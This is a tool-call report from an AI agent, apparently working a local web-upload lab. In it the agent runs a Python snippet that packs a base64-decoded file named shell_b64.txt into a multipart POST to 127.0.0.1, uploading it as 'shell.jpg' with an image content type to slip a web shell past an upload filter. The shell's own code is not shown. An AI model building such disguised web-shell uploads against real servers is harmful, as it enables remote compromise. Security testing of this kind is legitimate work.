# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MrP1J1Bq1IYN8LTxlPGfH4p8lh
- **Identifier**: build_upload_packet

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 << 'EOF'
    import base64, json
    b64=open('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/shell_b64.txt').read().strip()
    bound='BOUNDARY12345'
    part=(f'--{bound}\r\nContent-Disposition: form-data; name="userfile"; filename="shell.jpg"\r\nContent-Type: image/jpeg\r\n\r\n').encode()
    part+=base64.b64decode(b64)
    part+=f'\r\n--{bound}--\r\n'.encode()
    open('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/upload_packet.txt','wb').write(
     b'POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32863\r\nContent-Type: multipart/form-data; boundary='+bound.encode()+b'\r\nContent-Length: '+str(len(part)).encode()+b'\r\n\r\n'+part)
    print('packet written', len(part))
    EOF
runtime_id: 5ec6d2fe-dae6-4a53-a90b-57709ac88535
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 50,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
packet written 802

[info] Process observation complete in 50ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/8_bash_build_upload_packet/manifest.json)
